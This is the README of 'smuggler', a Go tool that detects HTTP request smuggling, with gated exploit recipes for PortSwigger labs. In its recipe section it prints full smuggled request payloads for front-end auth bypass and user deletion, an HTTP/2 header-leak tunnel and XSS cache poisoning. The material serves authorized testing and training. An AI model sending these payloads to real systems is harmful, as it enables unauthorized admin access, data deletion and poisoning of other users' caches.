# smuggler

<p align="center">
  <img src="https://img.shields.io/badge/go-%2300ADD8.svg?style=for-the-badge&logo=go&logoColor=white" alt="Go">
  <img src="https://img.shields.io/github/license/R0X4R/smuggler?style=for-the-badge" alt="License">
  <a href="https://github.com/R0X4R/smuggler/actions/workflows/ci.yml"><img src="https://img.shields.io/github/actions/workflow/status/R0X4R/smuggler/ci.yml?branch=main&style=for-the-badge&logo=githubactions&logoColor=white" alt="CI"></a>
  <a href="https://github.com/R0X4R/smuggler/releases"><img src="https://img.shields.io/github/v/release/R0X4R/smuggler?include_prereleases&style=for-the-badge&logo=github&logoColor=white" alt="Release"></a>
  <img src="https://img.shields.io/github/downloads/R0X4R/smuggler/total?style=for-the-badge&logo=github&logoColor=white" alt="Downloads">
  <a href="https://github.com/R0X4R/smuggler/pkgs/container/smuggler"><img src="https://img.shields.io/badge/docker-%230db7ed.svg?style=for-the-badge&logo=docker&logoColor=white" alt="Docker"></a>
  <img src="https://img.shields.io/badge/use%20authorized%20testing%20only-%23b60205.svg?style=for-the-badge" alt="Authorized testing only">
</p>

A small Go tool that finds HTTP request smuggling bugs. It writes requests byte by byte over `net.Conn` and `tls.Conn`. It skips `net/http` on purpose, because Go's HTTP client cleans up requests and hides the bug.

The bug is simple. A front-end proxy and a back-end app disagree about where a request ends. The extra bytes become the next request.

## Installation

### Go install

```bash
go install -v github.com/R0X4R/smuggler@latest
```

### Build from source

```bash
git clone https://github.com/R0X4R/smuggler.git && cd smuggler && go build -o smuggler .
```

Or put the binary in `$GOPATH/bin`:

```bash
git clone https://github.com/R0X4R/smuggler.git && cd smuggler && go install -v
```

### Docker

Images build for `linux/amd64` and `linux/arm64`.

```bash
docker pull ghcr.io/r0x4r/smuggler:latest
# or
docker pull aumeshan/smuggler:latest
```

Run it:

```bash
docker run --rm -i ghcr.io/r0x4r/smuggler -u https://target.com/ --timeout 5
docker run --rm -i -v "$(pwd)":/data ghcr.io/r0x4r/smuggler -r /data/request.txt --timeout 5
docker run --rm -i -v "$(pwd)":/data ghcr.io/r0x4r/smuggler -u https://target.com/ -o /data/results.txt
```

Build the image yourself:

```bash
docker build -t smuggler .
docker run --rm -i smuggler -h
```

## Verdicts

| Code  | Meaning                        | What to do                               |
| ----- | ------------------------------ | ---------------------------------------- |
| `VUL` | Probe confirmed the bug.       | Trust it, then check by hand.            |
| `SUS` | A signal, not proof.           | Look closer.                             |
| `INC` | Probe ran but learned nothing. | Try a longer timeout or check by hand.   |
| `SKP` | Probe was skipped.             | Nothing. Another probe already answered. |

Clean targets print no verdict lines. You only see the baseline and the summary.

Sample output:

```bash
[INF] Testing 1 target(s) with CL.TE,TE.CL,TE.TE,CL.0,DISCREPANCY
[INF] Verdicts: VUL vulnerable, SUS suspicious, INC inconclusive, SKP skipped
[INF] http://127.0.0.1:8080/ responds 200 in 4ms
[VUL] http://127.0.0.1:8080/ CL.TE/timing probe stalled 2.00s and the smuggled request answered 404
[SKP] http://127.0.0.1:8080/ TE.CL CL.TE already confirms this stack
[SKP] http://127.0.0.1:8080/ TE.TE CL.TE already confirms this stack
[SUC] Scan complete: 1 confirmed or suspicious probe result(s)
```

## Probes

Six probes run by default. The rest are opt-in.

| Probe            | Default | What it does                                                                                                                                                                                        |
| ---------------- | ------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `CL.TE`          | yes     | Sends `Content-Length: 4` with a chunked body that stops half way. A TE back-end waits, so the probe stalls. A second probe smuggles a GET for a random missing path and looks for a 404.           |
| `TE.CL`          | yes     | Sends a chunked body that is three bytes long to a CL back-end. The back-end stops early. Leftover bytes hit the follow-up request and come back as 400, 404, or 501.                               |
| `TE.TE`          | yes     | Replays the same cut chunk with bad `Transfer-Encoding` headers. Spaces, tabs, case games, duplicates, commas, quotes, and control bytes. Use `-m fast` (6), `default` (36), or `exhaustive` (985). |
| `CL.0`           | yes     | Sends a POST with a full request in the body. If the back-end ignores `Content-Length`, the body runs as a request. Best on static files and redirects.                                             |
| `0.CL`           | alias   | Runs the `CL.0` probe. From outside, both cases look the same.                                                                                                                                      |
| `DISCREPANCY`    | yes     | Sends normal and masked `Host` headers. A different status means one hop parsed the header in another way. Reports `SUS`.                                                                           |
| `PAUSE`          | opt-in  | Sends headers, waits 61 seconds, then sends the body. Catches pause-based desync. Slow. Use `--technique PAUSE`.                                                                                    |
| `H2.CL`          | opt-in  | Sends HTTP/2 with `content-length: 0` and a request in the body.                                                                                                                                    |
| `H2.TE`          | opt-in  | Sends HTTP/2 with `transfer-encoding: chunked` and a zero chunk plus a request.                                                                                                                     |
| `H2.CRLF`        | opt-in  | Puts `\r\n` in a header value. One probe adds `Transfer-Encoding`, one splits the request.                                                                                                          |
| `H2.TUNNEL.AUTH` | opt-in  | Puts `\r\n` in a header name. Pulls front-end headers into a reflected form field.                                                                                                                  |
| `H2.TUNNEL.PATH` | opt-in  | Puts `\r\n` in `:path`. Looks for a nested HTTP/1 response in the stream body.                                                                                                                      |

`H2.TUNNEL` runs both tunnel probes.

The default scan never exploits. It confirms the bug and stops. Lab recipes live behind `--exploit` and need `--confirm`.

TE.CL note: a single server that ignores `Transfer-Encoding` can look like TE.CL. Point it at the real front-end, not a bare origin.

## Flags

### Input and request

| Flag             | Default                              | What it does                                                                                                         |
| ---------------- | ------------------------------------ | -------------------------------------------------------------------------------------------------------------------- |
| `-u, -url`       | none                                 | Target URL.                                                                                                          |
| `-l, -list`      | none                                 | File of target URLs. Use `-` for stdin.                                                                              |
| `-r, -request`   | none                                 | Raw HTTP request file. Keeps path, cookies, auth, and headers. Drops framing headers.                                |
| `-send`          | off                                  | Sends the `-r` request once as written and prints the raw response.                                                  |
| `-h2`            | off                                  | Sends the `-r` request over HTTP/2 frames. Keeps `Content-Length` and `Transfer-Encoding`.                           |
| `-csd`           | none                                 | Prints a browser `fetch()` snippet for client-side desync. Put the outer URL here and the smuggled request in `-r`.  |
| `-csd-trigger`   | origin root                          | Follow-up URL for the `-csd` snippet.                                                                                |
| `-path`          | none                                 | Override the path for every probe.                                                                                   |
| `-host`          | none                                 | Override the Host header. Useful for vhosts and internal IPs.                                                        |
| `-H, -header`    | none                                 | Extra header as `Name: Value`. Repeat to add more. Beats a header from `-r`. A `Host` header here acts like `-host`. |
| `-timeout`       | `5`                                  | Network timeout in seconds.                                                                                          |
| `-t, -threads`   | `10`                                 | Number of targets to scan at once.                                                                                   |
| `-insecure`      | on                                   | Skip TLS checks.                                                                                                     |
| `-technique`     | `CL.TE,TE.CL,TE.TE,CL.0,DISCREPANCY` | Comma list of probes. See the Probes table.                                                                          |
| `-m, -mutations` | `default`                            | TE.TE header set: `fast`, `default`, or `exhaustive`.                                                                |
| `-pause`         | `61`                                 | Seconds a PAUSE probe waits before the body.                                                                         |

Positional URLs work too. Flags must come first, so `-u` is safer.

### Output

| Flag             | What it does                           |
| ---------------- | -------------------------------------- |
| `-o, -output`    | Append results to a file.              |
| `-j, -json`      | Print JSON lines. Errors go to stderr. |
| `-s, -silent`    | Show only `VUL` and `SUS` lines.       |
| `-nc, -no-color` | Turn off color.                        |

Exit codes: `0` when the scan ran. `1` for bad flags or when every target failed.

## Raw requests

Save a Burp request to a file and pass it with `-r`.

```
POST /account/settings HTTP/1.1
Host: target.com
Cookie: session=abc123
Authorization: Bearer eyJ...
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

```

| Part                                                                             | What happens                                                                   |
| -------------------------------------------------------------------------------- | ------------------------------------------------------------------------------ |
| Path, cookies, auth, other headers                                               | Kept and reused on every probe.                                                |
| `Host`, `Content-Length`, `Transfer-Encoding`, `Connection`, `Upgrade`, `Expect` | Dropped. Each probe writes its own framing.                                    |
| URL                                                                              | Comes from an absolute request line. Else from `Host`. A `:443` Host uses TLS. |
| `-u` and `-H`                                                                    | Win over the file.                                                             |

Use this to test the page behind your login. Anonymous pages rarely show smuggling bugs. Account forms, uploads, redirects, and static files are better spots.

## Gated recipes

Recipes do the lab step for you. They are off by default.

| Gate   | Rule                                                                           |
| ------ | ------------------------------------------------------------------------------ |
| Target | One target from `-u` or `-r`. No `-l`, no stdin, no positional targets.        |
| Host   | Localhost and `*.web-security-academy.net` only. `--force` allows other hosts. |
| Send   | Dry run by default. Add `--confirm` to send.                                   |

| Recipe       | Lab | What it does                                                                                                                              |
| ------------ | --- | ----------------------------------------------------------------------------------------------------------------------------------------- |
| `h2-auth`    | 19  | Leaks `X-FRONTEND-KEY` through `--leak-path` and `--leak-param`. Tunnels requests in a header name to `--admin-path` and the delete path. |
| `h2-cache`   | 20  | Tunnels a GET through `:path` with `--xss` and `--pad` on `--cache-target`. Then checks `--cache-path`.                                   |
| `admin-clte` | 6   | Smuggles a CL.TE request to `--admin-path` and the delete path. Uses `--internal-host`.                                                   |
| `admin-tecl` | 7   | Same, using TE.CL.                                                                                                                        |

### Exploit flags

No path is hardcoded to `/admin`.

| Flag                    | Default                                      | What it does                                                          |
| ----------------------- | -------------------------------------------- | --------------------------------------------------------------------- |
| `--exploit`             | none                                         | Recipe name. Use `list` to print all recipes.                         |
| `--confirm`             | off                                          | Send the recipe requests. Without it you only get a dry run.          |
| `--force`               | off                                          | Allow hosts outside localhost and `*.web-security-academy.net`.       |
| `--admin-path`          | `/admin`                                     | Admin panel path. Example: `/administrator` or `/manage`.             |
| `--delete-path`         | `<admin-path>/delete?username=<delete-user>` | Full delete URL. Overrides the derived path.                          |
| `--delete-user`         | `carlos`                                     | User name used in the derived delete URL.                             |
| `--internal-host`       | `localhost`                                  | Host header for the smuggled HTTP/1 admin request.                    |
| `--short-path`          | `/login`                                     | Short outer HEAD path for reading a tunnelled response.               |
| `--leak-path`           | `/`                                          | Page that reflects your input.                                        |
| `--leak-param`          | `search`                                     | Form field that is reflected.                                         |
| `--leak-length`         | `0`                                          | Fixed `Content-Length` for the leak probe. `0` tries a range.         |
| `--cache-path`          | `/`                                          | Page to poison in `h2-cache`.                                         |
| `--cache-target`        | `/resources?`                                | Tunnelled target prefix in `h2-cache`.                                |
| `--xss`                 | `<script>alert(1)</script>`                  | Payload in the `h2-cache` tunnelled path.                             |
| `--pad`                 | `8000`                                       | Number of `A` chars added to the tunnelled path.                      |
| `--cachebuster`         | none                                         | Extra query value for safe testing. Drop it for the final poison.     |
| `-I, --internal-header` | none                                         | Extra internal header for tunnelled requests. Can override a default. |

### Recipe commands and output

Each block is collapsed. Click to open.

<details>
<summary>List recipes</summary>

```bash
smuggler --exploit list
```

```text
recipes: h2-auth, h2-cache, admin-clte, admin-tecl
```

</details>

<details>
<summary>h2-auth: custom admin path</summary>

`--admin-path` sets the admin page. The delete path comes from it. Add `--confirm` to send.

```bash
smuggler -u https://LAB.web-security-academy.net/ --exploit h2-auth --admin-path /administrator
```

```text
[INF] dry run for h2-auth against https://LAB.web-security-academy.net/, add --confirm to send
--- step 1: leak front-end headers ---
POST / HTTP/2
foo: bar\r\nContent-Length: 150\r\n\r\nsearch=x: xyz

search=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA... (657 bytes)

--- step 2: tunnel /administrator ---
HEAD /login HTTP/2
foo: bar\r\n\r\nGET /administrator HTTP/1.1\r\nX-SSL-VERIFIED: 1\r\nX-SSL-CLIENT-CN: administrator\r\nX-FRONTEND-KEY: <leaked X-FRONTEND-KEY>\r\n\r\n: xyz

--- step 3: tunnel /administrator/delete?username=carlos ---
HEAD /login HTTP/2
foo: bar\r\n\r\nGET /administrator/delete?username=carlos HTTP/1.1\r\nX-SSL-VERIFIED: 1\r\nX-SSL-CLIENT-CN: administrator\r\nX-FRONTEND-KEY: <leaked X-FRONTEND-KEY>\r\n\r\n: xyz

```

</details>

<details>
<summary>h2-auth: delete path, leak flags, short path, and known key</summary>

`-I` sets `X-FRONTEND-KEY` and skips the leak at send time. `--delete-path` sets the full delete URL. `--leak-length` sets a fixed length. `--short-path`, `--leak-path`, and `--leak-param` fit the page to your target.

```bash
smuggler -u https://LAB.web-security-academy.net/ --exploit h2-auth --admin-path /administrator --delete-path '/administrator/delete?username=carlos' --short-path /login --leak-path / --leak-param search --leak-length 180 -I 'X-FRONTEND-KEY: 1234'
```

```text
[INF] dry run for h2-auth against https://LAB.web-security-academy.net/, add --confirm to send
--- step 1: leak front-end headers ---
POST / HTTP/2
foo: bar\r\nContent-Length: 180\r\n\r\nsearch=x: xyz

search=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA... (687 bytes)

--- step 2: tunnel /administrator ---
HEAD /login HTTP/2
foo: bar\r\n\r\nGET /administrator HTTP/1.1\r\nX-SSL-VERIFIED: 1\r\nX-SSL-CLIENT-CN: administrator\r\nX-FRONTEND-KEY: 1234\r\n\r\n: xyz

--- step 3: tunnel /administrator/delete?username=carlos ---
HEAD /login HTTP/2
foo: bar\r\n\r\nGET /administrator/delete?username=carlos HTTP/1.1\r\nX-SSL-VERIFIED: 1\r\nX-SSL-CLIENT-CN: administrator\r\nX-FRONTEND-KEY: 1234\r\n\r\n: xyz

```

</details>

<details>
<summary>h2-cache: cache path, target, payload, padding, and cachebuster</summary>

`--cache-path` is the page to poison. `--cache-target` is the tunnelled path prefix. `--xss` and `--pad` fill the tunnelled path. `--cachebuster` adds a safe test key.

```bash
smuggler -u https://LAB.web-security-academy.net/ --exploit h2-cache --cache-path /home --cache-target '/static?' --xss '<script>alert(1)</script>' --pad 16 --cachebuster 42
```

```text
[INF] dry run for h2-cache against https://LAB.web-security-academy.net/, add --confirm to send
--- step 1: tunnel a GET through :path ---
HEAD /home?cachebuster=42 HTTP/1.1\r\nHost: LAB.web-security-academy.net\r\n\r\nGET /static?<script>alert(1)</script>AAAAAAAAAAAAAAAA HTTP/1.1\r\nFoo: bar HTTP/2

--- step 2: check the cache ---
GET /home?cachebuster=42 HTTP/2

```

With `--confirm` it sends the HEAD poison, then GETs the cache path and prints `SUC` if the payload is in the body. Drop `--cachebuster` for the real poison.

</details>

<details>
<summary>admin-clte: admin path, internal host, and delete path</summary>

`--admin-path` sets the admin page. `--internal-host` sets the Host header in the smuggled request. `--delete-path` overrides the derived delete URL.

```bash
smuggler -u https://LAB.web-security-academy.net/ --exploit admin-clte --admin-path /manage --internal-host admin.internal --delete-path '/internal/remove?user=carlos'
```

```text
[INF] dry run for admin-clte against https://LAB.web-security-academy.net/, add --confirm to send
--- CL.TE admin (/manage) ---
POST / HTTP/1.1
Host: LAB.web-security-academy.net
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36
Content-Length: 64
Transfer-Encoding: chunked
Connection: keep-alive

0

GET /manage HTTP/1.1
Host: admin.internal
X-Ignore: x

GET / HTTP/1.1
Host: LAB.web-security-academy.net
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36
Accept: */*
Connection: keep-alive


--- CL.TE delete (/internal/remove?user=carlos) ---
POST / HTTP/1.1
Host: LAB.web-security-academy.net
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:143.0) Gecko/20100101 Firefox/143.0
Content-Length: 85
Transfer-Encoding: chunked
Connection: keep-alive

0

GET /internal/remove?user=carlos HTTP/1.1
Host: admin.internal
X-Ignore: x

GET / HTTP/1.1
Host: LAB.web-security-academy.net
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36 OPR/120.0.0.0
Accept: */*
Connection: keep-alive


```

</details>

<details>
<summary>admin-tecl: admin path and delete user</summary>

`--delete-user` fills the derived delete URL when `--delete-path` is not set.

```bash
smuggler -u https://LAB.web-security-academy.net/ --exploit admin-tecl --admin-path /manage --delete-user bob
```

```text
[INF] dry run for admin-tecl against https://LAB.web-security-academy.net/, add --confirm to send
--- TE.CL admin (/manage) ---
POST / HTTP/1.1
Host: LAB.web-security-academy.net
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:143.0) Gecko/20100101 Firefox/143.0
Content-Length: 4
Transfer-Encoding: chunked
Connection: keep-alive

74
POST /manage HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1

0

GET / HTTP/1.1
Host: LAB.web-security-academy.net
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Connection: keep-alive


--- TE.CL delete (/manage/delete?username=bob) ---
POST / HTTP/1.1
Host: LAB.web-security-academy.net
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36
Content-Length: 4
Transfer-Encoding: chunked
Connection: keep-alive

88
POST /manage/delete?username=bob HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1

0

GET / HTTP/1.1
Host: LAB.web-security-academy.net
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Connection: keep-alive


```

</details>

<details>
<summary>--confirm: real sends on the local lab</summary>

Without `--confirm` the recipe only prints. With it, requests go out. This run uses the local Docker lab on ports `8080` and `8081`.

```bash
smuggler -u http://127.0.0.1:8080/ --exploit admin-clte --confirm --admin-path /hello --delete-path /hello --timeout 2
smuggler -u http://127.0.0.1:8081/hello --exploit admin-tecl --confirm --admin-path /hello --delete-path /hello --timeout 2
```

```text
[INF] CL.TE tunnel for /hello saw statuses [200 200]
[INF] CL.TE tunnel for /hello saw statuses [200 200]
[INF] TE.CL tunnel for /hello saw statuses [200 200]
[INF] TE.CL tunnel for /hello saw statuses [200 200]
```

</details>

<details>
<summary>--force: host gate</summary>

Without `--force`, recipes refuse hosts outside localhost and academy labs.

```bash
smuggler -u https://example.com/ --exploit admin-clte
```

```text
[ERR] refusing admin-clte on example.com: recipes only run on localhost or *.web-security-academy.net unless --force is set
```

Add `--force` to allow the host. Only do this on hosts you own or have written permission to test.

</details>

## Lab coverage

There are 22 PortSwigger labs.

| Labs     | Topic                           | Tool                                                                                  |
| -------- | ------------------------------- | ------------------------------------------------------------------------------------- |
| 1, 4     | CL.TE timing and differential   | Automated.                                                                            |
| 2, 5     | TE.CL differential              | Automated.                                                                            |
| 3        | TE.TE obfuscated header         | Automated.                                                                            |
| 6, 7     | Front-end auth bypass           | Detect, then `--exploit admin-clte` or `admin-tecl`.                                  |
| 8        | Reveal front-end rewriting      | Manual. Needs a page that reflects input.                                             |
| 9, 10    | Capture requests, reflected XSS | Manual. Needs a storage gadget.                                                       |
| 11 to 14 | H2.CL, H2.TE, CRLF splitting    | Detect with `--technique H2.CL,H2.TE,H2.CRLF`.                                        |
| 15       | 0.CL                            | Alias to the CL.0 probe.                                                              |
| 16       | CL.0                            | Automated on the path you pick.                                                       |
| 17, 18   | Cache poisoning and deception   | Manual after a confirmed desync.                                                      |
| 19, 20   | HTTP/2 tunnelling               | Detect with `--technique H2.TUNNEL`. Complete with `--exploit h2-auth` or `h2-cache`. |
| 21       | Client-side desync              | Manual. `-csd` prints the browser snippet.                                            |
| 22       | Pause-based desync              | Automated with `--technique PAUSE`.                                                   |

H2 probes use raw HEADERS and DATA frames. They try ALPN, then retry without ALPN for hidden HTTP/2 support. If the target has no h2, you get `INC` with the reason.

## Local lab

`lab/` has a two-hop Docker setup. Small Go servers sit on each side. You can switch how each side reads body length, so the bug shows up on purpose.

```
cd lab
docker compose up -d --build
```

| Port   | Setup                                      | Good for                             |
| ------ | ------------------------------------------ | ------------------------------------ |
| `8080` | CL front-end to TE back-end                | CL.TE                                |
| `8081` | TE front-end to CL back-end                | TE.CL                                |
| `8082` | Bare TE server                             | Clean control. Should stay quiet.    |
| `8083` | Bare CL server                             | Shows the TE.CL single-server limit. |
| `8084` | Back-end ignores length under `/resources` | CL.0                                 |

```
smuggler -u http://127.0.0.1:8080/ --timeout 2
smuggler -u http://127.0.0.1:8081/hello --timeout 2
smuggler -u http://127.0.0.1:8082/ --timeout 2
smuggler -u http://127.0.0.1:8084/resources/blog.svg --timeout 2 --technique CL.0
```

| Port   | Expected                                           |
| ------ | -------------------------------------------------- |
| `8080` | One `VUL` for CL.TE. `SKP` for TE.CL and TE.TE.    |
| `8081` | One `VUL` for TE.CL. Clear results stay hidden.    |
| `8082` | No verdict lines. Just baseline and summary.       |
| `8084` | `VUL` for CL.0 on `/resources`. Quiet on `/hello`. |

The lab is test scaffolding. It is listed in `.git/info/exclude` and is not committed.

## Limits

| Limit                                                  | What to do                                                       |
| ------------------------------------------------------ | ---------------------------------------------------------------- |
| A slow target can look like a stall.                   | Use a longer timeout. Check by hand.                             |
| PAUSE must match the target timeout.                   | Try a few `--pause` values.                                      |
| TE.CL flags a bare CL server.                          | Point it at the real front-end.                                  |
| H2.TUNNEL.AUTH needs a reflecting page.                | Set `--leak-path` and `--leak-param`, or pass `-I`.              |
| H2.TUNNEL.PATH depends on response lengths.            | Adjust the outer path. For `h2-cache`, tune `--pad`.             |
| H2 probes can miss with two streams on one connection. | Ordering is up to the front-end. Check by hand.                  |
| Client-side desync lives in the browser.               | Use `-csd` to print the snippet.                                 |
| Exploits are dangerous on live targets.                | Recipes need `--confirm` and stay on lab hosts unless `--force`. |
